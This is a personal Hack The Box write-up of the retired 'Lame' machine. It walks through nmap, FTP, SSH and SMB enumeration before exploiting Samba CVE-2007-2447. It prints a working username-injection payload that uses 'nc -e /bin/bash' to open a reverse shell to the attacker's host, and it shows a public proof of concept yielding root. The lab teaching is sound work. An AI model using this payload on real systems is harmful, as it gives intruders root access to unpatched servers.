---
map_path: ["nmap-host-discovery","nmap-service-enumeration"]
technique_map_techniques: ["nmap-host-discovery","nmap-service-enumeration"]
aliases: ["/posts/htb-machine-lame/"]
title: "Understanding the Attack Path — HTB Lame"
seo_title: "HTB Lame Writeup – Understanding the Attack Path"
machine_name: "Lame"
platform: "Hack The Box"
description: "A beginner-friendly HTB Lame writeup exploring the attack path, enumeration, rabbit holes and the reasoning behind each decision."
date: 2026-11-04 12:01:35 +0300
image: 'images/posts/HTB-Lame-write-up.jpg'

tags: [write-up]
tags_color: '#df1b1b'

difficulty: "Easy"
os: "Linux"
approach: "Guided"
htb_release_date: 2017-03-14
vulnerable_service:
  - "Samba 3.0.20"
cve:
  - "CVE-2007-2447"


vulnerability:
  - "Remote Code Execution"

technology:
  - "SAMBA"

technique:
  - "Reverse Shell"
show_all_header_tags: true
---

## Introduction

Every journey has to start somewhere, and for me, that place is Lame.

Released on March 14, 2017, Lame was the first machine published on Hack The Box. Almost a decade later, I’ve decided to start my own journey from the very beginning, working my way through retired machines and documenting what I learn along the way.

There are probably hundreds of write-ups available for this machine already. So why am I writing another one?

Because whenever I followed a walkthrough, I often found myself asking the same question.

**How did you know what to do next?**

Why did you choose that particular service? What caught your attention in the output? Why did you abandon one approach and try another?

These are the questions I want to explore throughout this series.

I’ll document my reasoning, mistakes, assumptions and rabbit holes along the way. Some machines I’ll solve independently. Others will require hints, documentation or walkthroughs. I’ll be transparent about that, because learning from other people’s work is part of the process.

My goal is to develop a methodology that I can apply to unfamiliar machines, understand the decisions behind each step and eventually become more independent.

And hopefully, if you’re learning alongside me, you’ll find something useful here too.

Let’s see what Lame has to teach us. :)

---



In this section, I’ll walk you through my initial observations, the assumptions I made, and the rabbit holes I went down along the way. I’ll also explain what caught my attention and how I interpreted the results.

## Known Target IP {#11-host-discovery}

**Target:** Lame (`10.129.4.186`)

Before running any port scans, I verified basic reachability from my Kali session. I once spent far too long troubleshooting my own connection before checking whether the target was even up—lesson learned.

```shell-session
ping -c 3 -W 2 10.129.4.186
PING 10.129.4.186 (10.129.4.186) 56(84) bytes of data.
64 bytes from 10.129.4.186: icmp_seq=1 ttl=63 time=7.28 ms
64 bytes from 10.129.4.186: icmp_seq=2 ttl=63 time=7.76 ms
64 bytes from 10.129.4.186: icmp_seq=3 ttl=63 time=7.92 ms

--- 10.129.4.186 ping statistics ---
3 packets transmitted, 3 received, 0% packet loss, time 2003ms
rtt min/avg/max/mdev = 7.282/7.653/7.918/0.270 ms
```

{{< collapsible-table show="Show ping breakdown" hide="Hide ping breakdown" >}}
| Part | Meaning |
| --- | --- |
| `ping` | Sends ICMP Echo Requests and reports the replies. |
| `-c 3` | Sends three Echo Requests. |
| `-W 2` | Sets the reply timeout to two seconds. |
| `PING 10.129.4.186 (10.129.4.186)` | Shows the destination and its resolved IPv4 address. They are identical because the destination was given as an IP address. |
| `56(84) bytes of data` | Each request carries 56 bytes of payload. With the 8-byte ICMP header and 20-byte IPv4 header, the IPv4 packet is 84 bytes. |
| `64 bytes from 10.129.4.186` | An Echo Reply arrived from this address. The 64 bytes count the 56-byte payload plus the 8-byte ICMP header. |
| `icmp_seq=1`, `2`, `3` | The sequence numbers match replies to the three requests. |
| `ttl=63` | The reply arrived with 63 remaining in its IPv4 Time to Live field. The starting TTL is unknown, so this value alone cannot identify the OS or establish the hop count. |
| `time=7.28 ms` | The round-trip time for the first reply. Each reply line has its own measurement. |
| `--- 10.129.4.186 ping statistics ---` | Marks the start of the summary for this destination. |
| `3 packets transmitted, 3 received, 0% packet loss` | All three requests received replies during this test. This confirms ICMP reachability from the lab client at that moment. It does not show which ports are open. |
| `time 2003ms` | The overall elapsed time for the ping run, including the spacing between requests. |
| `rtt min/avg/max/mdev` | The shortest, average, and longest round-trip times, followed by their standard deviation, all in milliseconds. |
| `7.282/7.653/7.918/0.270 ms` | The average was 7.653 ms. The slowest reply was 7.918 ms, and the standard deviation was 0.270 ms. |
{{< /collapsible-table >}}

All three probes came back with 0% packet loss and an average RTT of 7.65 ms, confirming the target was reachable over the VPN.

**Why ICMP alone isn’t enough:** A ping reply only proves the host is online and answering echo requests. It says nothing about which ports or services are exposed—and conversely, hosts that drop ICMP can still be running live services. 

> Treat TTL and ping results as a quick sanity check, then verify everything with proper enumeration (such as Nmap).

{{< technique-map-link node="nmap-host-discovery" label="Known Target IP" >}}

---

## Port and Service Enumeration {#12-port-and-service-enumeration}

### Full TCP Port Scan

After confirming reachability, I ran a full TCP port sweep to make sure nothing was hiding on non-standard ports, keeping it fast with `--min-rate 1000` and saving the output to `tcp_all.nmap`.


```shell-session
nmap -p- --min-rate 1000 -T4 -n -Pn 10.129.4.186 -oN tcp_all.nmap
Starting Nmap 7.95 ( https://nmap.org ) at 2026-12-26 06:14 EST
Nmap scan report for 10.129.4.186
Host is up (0.0072s latency).
Not shown: 65530 filtered tcp ports (no-response)
PORT     STATE SERVICE
21/tcp   open  ftp
22/tcp   open  ssh
139/tcp  open  netbios-ssn
445/tcp  open  microsoft-ds
3632/tcp open  distccd

Nmap done: 1 IP address (1 host up) scanned in 113.48 seconds


```


{{< collapsible-table show="Show command breakdown" hide="Hide command breakdown" >}}
| Part | Meaning |
| --- | --- |
| `nmap` | Runs the Nmap port scanner. |
| `-p-` | Scans all 65,535 TCP ports (not just the default top 1,000), so nothing hides on a non-standard port. |
| `--min-rate 1000` | Sends at least 1,000 packets per second to speed up the scan over the VPN. |
| `-T4` | Uses an aggressive timing template for faster scanning on reasonably reliable networks. |
| `-n` | Disables DNS resolution to save time and avoid unnecessary traffic. |
| `-Pn` | Skips host discovery (treats the target as online), since reachability was already confirmed with `ping`. |
| `10.129.4.186` | Target IP address (HTB Lame). |
| `-oN tcp_all.nmap` | Saves the output in normal human-readable format to `tcp_all.nmap` for later reference. |
{{< /collapsible-table >}}


Two details stood out immediately from this output:

* 65530 filtered ports (no-response): filtered doesn't necessarily mean a strict firewall is actively rejecting traffic—it can simply mean Nmap didn't receive a reply, either because the host silently drops probes or because packets were lost under --min-rate 1000.

* Why -p- pays off: Port 3632/tcp (distccd) is a classic example of a service that a quick top-1000 scan can easily miss. Scanning the full TCP range takes a bit longer, but it saves you from chasing dead ends later.

With the five open TCP ports mapped (21, 22, 139, 445, and 3632), the next step is running targeted service detection and default NSE scripts against only those ports.

### Service & Version Detection


```shell-session
nmap -p 21,22,139,445,3632 -sC -sV -n -Pn 10.129.4.186 -oN tcp_services.nmap
Starting Nmap 7.95 ( https://nmap.org ) at 2026-12-26 06:28 EST
Nmap scan report for 10.129.4.186
Host is up (0.12s latency).

PORT     STATE SERVICE     VERSION
21/tcp   open  ftp         vsftpd 2.3.4
|_ftp-anon: Anonymous FTP login allowed (FTP code 230)
| ftp-syst: 
|   STAT: 
| FTP server status:
|      Connected to 10.10.15.106
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      vsFTPd 2.3.4 - secure, fast, stable
|_End of status
22/tcp   open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
| ssh-hostkey: 
|   1024 60:0f:cf:e1:c0:5f:6a:74:d6:90:24:fa:c4:d5:6c:cd (DSA)
|_  2048 56:56:24:0f:21:1d:de:a7:2b:ae:61:b1:24:3d:e8:f3 (RSA)
139/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp  open  netbios-ssn Samba smbd 3.0.20-Debian (workgroup: WORKGROUP)
3632/tcp open  distccd     distccd v1 ((GNU) 4.2.4 (Ubuntu 4.2.4-1ubuntu4))
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Host script results:
|_smb2-time: Protocol negotiation failed (SMB2)
|_clock-skew: mean: 2h31m07s, deviation: 3h32m10s, median: 1m05s
| smb-os-discovery: 
|   OS: Unix (Samba 3.0.20-Debian)
|   Computer name: lame
|   NetBIOS computer name: 
|   Domain name: hackthebox.gr
|   FQDN: lame.hackthebox.gr
|_  System time: 2026-12-26T06:29:23-05:00
| smb-security-mode: 
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 52.49 seconds
```

| Command part | Meaning in this scan |
| --- | --- |
| `nmap` | Starts Nmap. |
| `-p 21,22,139,445,3632` | Limits this TCP scan to the five listed ports. |
| `-sC` | Runs applicable scripts from Nmap’s default set. The `smb-security-mode` block above is one example of script output. |
| `-sV` | Probes open ports to identify the services and estimate their versions. These results appear in the SERVICE and VERSION columns. |
| `-n` | Skips reverse DNS lookups for the target IP address. |
| `-Pn` | Treats the target as online and proceeds to port scanning without a separate host discovery check. |
| `10.129.4.186` | The IPv4 address assigned to Lame for this session. |
| `-oN tcp_services.nmap` | Writes the report in Nmap’s normal text format to `tcp_services.nmap` in the current directory. |

What Caught My Attention
* FTP (21/tcp) — vsftpd 2.3.4: Anonymous login is allowed (FTP code 230).

```shell-session
21/tcp   open  ftp         vsftpd 2.3.4
  |_ftp-anon: Anonymous FTP login allowed (FTP code 230)
```

* SMB (139/445/tcp) — Samba 3.0.20-Debian: smb-os-discovery confirms the host is Unix/Linux (lame.hackthebox.gr), SMB2 negotiation fails (so it's older SMBv1), guest access works at the session level, and message_signing is disabled.

```shell-session
139/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp  open  netbios-ssn Samba smbd 3.0.20-Debian (workgroup: WORKGROUP)
|_smb2-time: Protocol negotiation failed (SMB2)
| smb-os-discovery: 
|   OS: Unix (Samba 3.0.20-Debian)
|   FQDN: lame.hackthebox.gr
| smb-security-mode: 
|   account_used: guest
|_  message_signing: disabled (dangerous, but default)
```

* distccd (3632/tcp) — distccd v1: Caught only because of the full -p- sweep.

```shell-session
3632/tcp open  distccd     distccd v1 ((GNU) 4.2.4 (Ubuntu 4.2.4-1ubuntu4))
```

* SSH (22/tcp) — OpenSSH 4.7p1: Very old release.

```shell-session
22/tcp   open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
```
### UDP Top Ports Scan

To make sure nothing was hiding on the UDP side (such as SNMP or TFTP), I finished the initial Nmap pass with a scan of the top 20 common UDP ports, saving the results to `udp_top20.nmap`.

```shell-session
sudo nmap -sU --top-ports 20 -sV -n -Pn 10.129.4.186 -oN udp_top20.nmap
Starting Nmap 7.95 ( https://nmap.org ) at 2026-12-26 06:56 EST
Nmap scan report for 10.129.4.186
Host is up (0.0090s latency).

PORT      STATE         SERVICE      VERSION
53/udp    open|filtered domain
67/udp    open|filtered dhcps
68/udp    open|filtered dhcpc
69/udp    open|filtered tftp
123/udp   open|filtered ntp
135/udp   open|filtered msrpc
137/udp   open|filtered netbios-ns
138/udp   open|filtered netbios-dgm
139/udp   closed        netbios-ssn
161/udp   open|filtered snmp
162/udp   open|filtered snmptrap
445/udp   closed        microsoft-ds
500/udp   open|filtered isakmp
514/udp   open|filtered syslog
520/udp   open|filtered route
631/udp   open|filtered ipp
1434/udp  open|filtered ms-sql-m
1900/udp  open|filtered upnp
4500/udp  open|filtered nat-t-ike
49152/udp open|filtered unknown

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 122.34 seconds
```

{{< collapsible-table show="Show command breakdown" hide="Hide command breakdown" >}}
| Part | Meaning |
| --- | --- |
| `sudo` | Required for raw-socket UDP scanning (`-sU`). |
| `-sU` | Runs a UDP port scan instead of TCP. |
| `--top-ports 20` | Limits the scan to the 20 most common UDP ports to keep scan time reasonable. |
| `-sV` | Attempts service/version detection on responsive UDP ports. |
| `-n -Pn` | Keeps DNS resolution off and skips host discovery. |
| `-oN udp_top20.nmap` | Saves the output to `udp_top20.nmap`. |
{{< /collapsible-table >}}


What This Output Actually Tells Us

* No confirmed `open` UDP ports

18 of the 20 ports came back as `open|filtered`, meaning Nmap received no reply at all—which is completely normal when UDP probes are dropped silently. It does not confirm those services are running.

```shell-session
53/udp    open|filtered domain
69/udp    open|filtered tftp
161/udp   open|filtered snmp
```


* Those two returned explicit ICMP Port Unreachable responses, confirming nothing is listening on UDP there (we already know SMB/NetBIOS are live on TCP).

```shell-session
closed on 139/udp and 445/udp
```
```shell-session
139/udp   closed        netbios-ssn
445/udp   closed        microsoft-ds
```


* Scope limit

Because this only checked the top 20 ports, any UDP service outside that list remains untested for now—fair trade-off when TCP already gave us several strong leads.

```shell-session
49152/udp open|filtered unknown
```
### Enumeration Summary & Next Priorities

Across all three Nmap passes (`tcp_all.nmap`, `tcp_services.nmap`, and `udp_top20.nmap`), the initial attack surface narrows down to **five open TCP ports** and **no confirmed open UDP ports** among the top 20.

| Port / Proto | Service | Detected Version | Priority | First Check |
| --- | --- | --- | --- | --- |
| `445/tcp`, `139/tcp` | SMB / NetBIOS | `Samba smbd 3.0.20-Debian` | **High** | Enumerate shares/permissions and verify known Samba 3.0.20 RCE vectors. |
| `3632/tcp` | distccd | `distccd v1` (GCC 4.2.4) | **High** | Check for unauthenticated command execution via `distcc`. |
| `21/tcp` | FTP | `vsftpd 2.3.4` | **Medium** | Inspect anonymous FTP contents first; treat banner-driven exploits carefully. |
| `22/tcp` | SSH | `OpenSSH 4.7p1` | **Low** | Keep in reserve in case credentials or keys surface later. |
| Top 20 UDP | Various | Mostly `open|filtered` | **Low** | No actionable leads here; revisit only if TCP enumeration stalls. |

* **Key takeaway:** Full TCP scanning (`-p-`) paid off immediately by exposing `3632/tcp`, while the UDP check confirmed we aren't missing an obvious SNMP/TFTP foothold before diving into active service checks.

Next up: active enumeration of:

* **FTP (`21`)**.  **SMB (`139/445`)**, **distccd (`3632`)**, and 

---
## Service-Specific Enumeration
### FTP - Inconclusive Lead {#13-ftp}


Anonymous FTP access was allowed by the service scan, so I checked the directory contents directly before looking into version-specific issues.

```shell-session
ftp 10.129.4.186
Connected to 10.129.4.186.
220 (vsFTPd 2.3.4)
Name (10.129.4.186:root): anonymous
331 Please specify the password.
Password: 
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> ls
229 Entering Extended Passive Mode (|||43123|).
150 Here comes the directory listing.
226 Directory send OK.
ftp> 
```
> **Status: Inconclusive** — Anonymous login worked, but the root directory returned no files. The banner reported `vsftpd 2.3.4`, which I did not test further—a version string alone neither confirms nor rules out an exploitable backdoor on this host.


---

### SSH - Inconclusive Lead

Following up on the Nmap scan, which identified `OpenSSH 4.7p1`, I ran a quick `searchsploit` check just to see if anything stood out before moving on:

```shell-session
searchsploit openssh 4.7
---------------------------------------------- ---------------------------------
 Exploit Title                                |  Path
---------------------------------------------- ---------------------------------
OpenSSH 2.3 < 7.7 - Username Enumeration      | linux/remote/45233.py
OpenSSH 2.3 < 7.7 - Username Enumeration (PoC | linux/remote/45210.py
OpenSSH < 6.6 SFTP (x64) - Command Execution  | linux_x86-64/remote/45000.c
OpenSSH < 6.6 SFTP - Command Execution        | linux/remote/45001.py
OpenSSH < 7.4 - 'UsePrivilegeSeparation Disab | linux/local/40962.txt
OpenSSH < 7.4 - agent Protocol Arbitrary Libr | linux/remote/40963.txt
OpenSSH < 7.7 - User Enumeration (2)          | linux/remote/45939.py
---------------------------------------------- ---------------------------------
Shellcodes: No Results
```

> **Status: Inconclusive** — A quick searchsploit openssh 4.7 returned only broad version matches (username enumeration, config-dependent SFTP/agent entries, and a local UsePrivilegeSeparation note). Since SSH rarely gives a quick foothold without credentials, I parked port 22 as inconclusive and moved on to SMB.

### SMB - Foothold Path {#15-smb}

With FTP returning an empty directory and SSH parked as inconclusive, I moved on to Samba (`139/445/tcp`). The scan flagged `Samba 3.0.20-Debian`, so I started by listing available shares anonymously:

```shell-session
smbclient -L //10.129.4.186 -N
Protocol negotiation to server 10.129.4.186 (for a protocol between SMB2_02 and SMB3) failed: NT_STATUS_CONNECTION_DISCONNECTED

```
Well, that was quick. :) But the error is useful: my client attempted SMB2/SMB3 negotiation, while this older server appears to require SMB1 (also called NT1).

I tried specifying NT1:

```shell-session
smbclient -L //10.129.4.186 -N -p 445 -m NT1
lp_load_ex: Max protocol NT1 is less than min protocol SMB2_02.
Protocol negotiation to server 10.129.4.186 (for a protocol between SMB2_02 and NT1) failed: NT_STATUS_INVALID_PARAMETER_MIX

```

Another error, but this one practically tells me what to fix. I set the maximum protocol to NT1, while the client’s minimum was still SMB2. Those settings contradict each other.

Let’s explicitly allow SMB1 as the minimum too:

```shell-session
smbclient -L //10.129.4.186 -N -p 445 --option='client min protocol=NT1' -m NT1
Anonymous login successful

	Sharename       Type      Comment
	---------       ----      -------
	print$          Disk      Printer Drivers
	tmp             Disk      oh noes!
	opt             Disk      
	IPC$            IPC       IPC Service (lame server (Samba 3.0.20-Debian))
	ADMIN$          IPC       IPC Service (lame server (Samba 3.0.20-Debian))
Reconnecting with SMB1 for workgroup listing.
Anonymous login successful

	Server               Comment
	---------            -------

	Workgroup            Master
	---------            -------
	WORKGROUP            LAME
```

Success! We can list the shares without supplying a password. The `--option` flag changes the client’s minimum protocol for this command.

> One lesson already: a failed connection doesn’t necessarily mean the service is unavailable. Read the error before moving on.

Exploring the Shares
The tmp share caught my attention, partly because of its comment: oh noes!. That sounds inviting. :)

```shell-session
smbclient //10.129.4.186/tmp -N --option='client min protocol=NT1' -m NT1
Anonymous login successful
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Sat Dec 26 10:21:53 2026
  ..                                 DR        0  Sat Oct 31 03:33:58 2020
  orbit-makis                        DR        0  Sat Dec 26 06:25:31 2026
  .ICE-unix                          DH        0  Fri Dec 25 13:30:52 2026
  vmware-root                        DR        0  Fri Dec 25 13:31:22 2026
  .X11-unix                          DH        0  Fri Dec 25 13:31:18 2026
  gconfd-makis                       DR        0  Sat Dec 26 06:25:31 2026
  5553.jsvc_up                        R        0  Fri Dec 25 13:32:03 2026
  .X0-lock                           HR       11  Fri Dec 25 13:31:18 2026
  vgauthsvclog.txt.0                  R     1600  Fri Dec 25 13:30:50 2026

		7282168 blocks of size 1024. 5383948 blocks available
smb: \> 
```

So anonymous access works, and I can list files. But can I write to the share? I created a test directory and then removed it:

```shell-session
smb: \> mkdir htb-test
smb: \> rmdir htb-test
smb: \> 
```

Neither command returned an error. That confirms I could create and remove a directory in tmp anonymously. Interesting, but write access alone is not remote code execution. I’d still need a way to make the server execute something I put there.

Next I checked opt. After leaving the interactive smbclient prompt, I ran:

```shell-session
smbclient //10.129.4.186/opt -N --option='client min protocol=NT1' -m NT1
Anonymous login successful
tree connect failed: NT_STATUS_ACCESS_DENIED
```

> Since the shares themselves didn't give me a direct foothold (`tmp` is writable, `opt` is denied), I pivoted from share configuration to the service version itself — `Samba 3.0.20-Debian` — to check for known remote code execution issues before moving on to another port.

---

## Foothold

Starting with `searchsploit` for `Samba 3.0.20` (leaving `distccd` on `3632` for later if needed):

```shell-session
searchsploit samba 3.0.20

---------------------------------------------- ---------------------------------
 Exploit Title                                |  Path
---------------------------------------------- ---------------------------------
Samba 3.0.10 < 3.3.5 - Format String / Securi | multiple/remote/10095.txt
Samba 3.0.20 < 3.0.25rc3 - 'Username' map scr | unix/remote/16320.rb
Samba < 3.0.20 - Remote Heap Overflow         | linux/remote/7701.txt
Samba < 3.6.2 (x86) - Denial of Service (PoC) | linux_x86/dos/36741.py
---------------------------------------------- ---------------------------------
Shellcodes: No Results
```
The second result stood out: Samba 3.0.20 < 3.0.25rc3 — Username Map Script Command Execution. Our reported version falls in that range, and command execution sounds much more promising than a denial-of-service proof of concept.

Of course, a version match is only a lead. It doesn't prove that the vulnerable configuration is enabled.

I checked the exploit details:

```shell-session
searchsploit -x 16320

  Exploit: Samba 3.0.20 < 3.0.25rc3 - 'Username' map script' Command Execution (Metasploit)
      URL: https://www.exploit-db.com/exploits/16320
     Path: /usr/share/exploitdb/exploits/unix/remote/16320.rb
    Codes: CVE-2007-2447, OSVDB-34700
 Verified: True
File Type: Ruby script, ASCII text
```

There it is: CVE-2007-2447. The Exploit-DB entry points to a Metasploit module, but I don't want to rely on Metasploit for these writeups if I can understand and reproduce the technique another way.

### What Does the Exploit Actually Do?

To inspect the actual payload mechanics without opening Metasploit, I pulled the exploit source via `searchsploit -x unix/remote/16320.rb` .

```shell-session
[...]
username = "/=`nohup " + payload.encoded + "`"
simple.client.session_setup_ntlmv1(username, ...)
[...]
```
With the mechanics clear, I searched for a standalone Python proof of concept that avoids Metasploit overhead and came across [Rushikesh-a-Bhujbal/CVE-2007-2447](https://github.com/rushikesh-a-bhujbal/CVE-2007-2447). Before running anything against the lab, I did a quick read-through of the script to confirm how it handles the payload and listener parameters.


```shell-session
git clone https://github.com/rushikesh-a-bhujbal/CVE-2007-2447.git
cd CVE-2007-2447
```
>The proof of concept uses the Impacket library. It ran in my lab environment without any additional dependency installation.

The important configuration:

```shell-session
kali_ip = "YOUR_KALI_IP"
target_ip = "TARGET_IP"
target_port = 445
listening_port = 4444
```
### Understanding Why This Exploit Works

Before running the exploit, I wanted to understand what makes this particular username dangerous.

CVE-2007-2447 affects Samba's username map script functionality. When this feature is enabled, Samba can pass a supplied username to an external script to map it to a local account.

In vulnerable versions, the username isn't handled safely. Special characters can be interpreted by the shell, allowing an attacker to inject operating system commands.

Let's look at the payload:

```shell-session
username = f"/=`nohup nc -e /bin/bash {kali_ip} {listening_port}`"
```

Here's what matters:


| Component | Explanation |
|---|---|
| `/=` | Part of the crafted username used to trigger the vulnerable behavior. |
| Backticks (`` ` ``) | Tell the shell to execute the command inside them. |
| `nohup` | Runs the command without terminating it when a hangup signal is received. |
| `nc -e /bin/bash` | Uses Netcat to launch a Bash shell over the connection. |
| `{kali_ip}` | The IP address of my Kali machine. |
| `{listening_port}` | The port where the Python exploit is waiting for a connection. |

The important part is that Samba processes the malicious username during authentication. The injected command can execute before a successful login is required.

On Lame, the vulnerable Samba process executes the command with root privileges. That's why the resulting reverse shell runs as root, without any additional privilege escalation.

This is a good example of why a seemingly simple authentication request can become a remote code execution vulnerability.

This script listens on port 4444, then attempts an SMB login with a username containing a command that asks the target to connect back to Kali.

First, I checked my HTB VPN address:

```shell-session
ip -4 addr show tun0
4: tun0: <POINTOPOINT,MULTICAST,NOARP,UP,LOWER_UP> mtu 1500 qdisc fq_codel state UNKNOWN group default qlen 500
    inet 10.10.15.54/23 scope global tun0
       valid_lft forever preferred_lft forever
```


Then I edited main.py to use the addresses from this session:


```shell-session
kali_ip = "10.10.15.54"
target_ip = "10.129.12.112"
```
> No separate nc -lvnp 4444 is needed here: the Python script starts its own listener.

Time to see whether the theory works.

```shell-session
python3 main.py
[*] Listening on port 4444...
[+] Payload sent. Waiting for shell...
[+] Shell received from ('10.129.12.112', 41710)
> 
```
Wait. We got a shell? Let's check who we are.

```shell-session
> whoami
root
> id
uid=0(root) gid=0(root)
```

Root. Just like that. :)

> No separate privilege escalation was needed. The command executed through the vulnerable Samba service gave us a shell running as root.

### Finding the Flags

With root access, the next step was to locate the two HTB flags. Instead of guessing their locations, I used find:

```shell-copy
find / -type f \( -name "root.txt" -o -name "user.txt" \) 2>/dev/null
```
Both files were there. I then read them using their full paths (flag values omitted here): 

```shell-session
/home/*******/user.txt
/*******/root.txt
```

| Option | Description |
|--------|-------------|
| `find` | Searches for files and directories |
| `/` | Starts searching from the root directory |
| `-type f` | Searches for regular files only |
| `\(` | Starts a group of search conditions |
| `-name "root.txt"` | Searches for a file named root.txt |
| `-o` | Logical OR operator |
| `-name "user.txt"` | Searches for a file named user.txt |
| `\)` | Closes the group of search conditions |
| `2>` | Redirects standard error (stderr) |
| `/dev/null` | Discards error messages |

---

## Lessons Learned

Lame was my first machine in this journey, and it taught me more than just how to exploit an old Samba vulnerability.

The biggest lesson? Finding an open port or a potential exploit is only the beginning. Understanding what the results mean, why something fails, and what to try next is where the real learning happens.


### Attack Path Summary

> This diagram summarizes my workflow. Anonymous SMB share access and smbclient protocol settings were part of the enumeration process, not prerequisites for exploiting the Samba command injection vulnerability (CVE-2007-2447).

<ol class="attack-path" aria-label="Lame attack path">
  <li class="attack-path-enumeration">Nmap Enumeration</li>
  <li class="attack-path-enumeration">Samba 3.0.20-Debian Discovered</li>
  <li class="attack-path-enumeration">SMB Enumeration (Ports 139 &amp; 445)</li>
  <li class="attack-path-enumeration">SMB Protocol Negotiation Failed</li>
  <li class="attack-path-enumeration">SMB1 / NT1 Configuration</li>
  <li class="attack-path-enumeration">Anonymous Share Access</li>
  <li class="attack-path-research">SearchSploit Research</li>
  <li class="attack-path-research">CVE-2007-2447 Identified</li>
  <li class="attack-path-outcome">Username Map Script Injection</li>
  <li class="attack-path-outcome">Python Exploit (Impacket)</li>
  <li class="attack-path-outcome">Reverse Shell</li>
  <li class="attack-path-outcome"><strong>ROOT</strong> <code>uid=0</code></li>
</ol>

---

### Field Notes

- **Read the protocol error first:** `NT_STATUS_CONNECTION_DISCONNECTED` pointed straight to legacy SMB negotiation—fixing `NT1` (`client min protocol`) mattered more than swapping tools.
- **Keep shares and RCE separate:** `tmp` being writable was a real finding, not a shell; `CVE-2007-2447` came from the version pivot, not the share layout.
- **Verify PoCs before running them:** checking the `username` injection in `16320.rb` and reading the Python script kept the foothold transparent.
- **A root prompt isn't a working TTY:** basic reverse shells lie about output—treat stability and privilege as separate problems.
- **Label gaps honestly:** parking FTP and SSH as inconclusive and leaving `distccd` untouched kept the write-up accurate to what was actually tested.

### Closing Thoughts

Guided walkthroughs are useful when you treat them as a sanity check rather than a script—reproducing the pivot and writing down why branches stopped is what sticks.

One box down; on to the next. :)
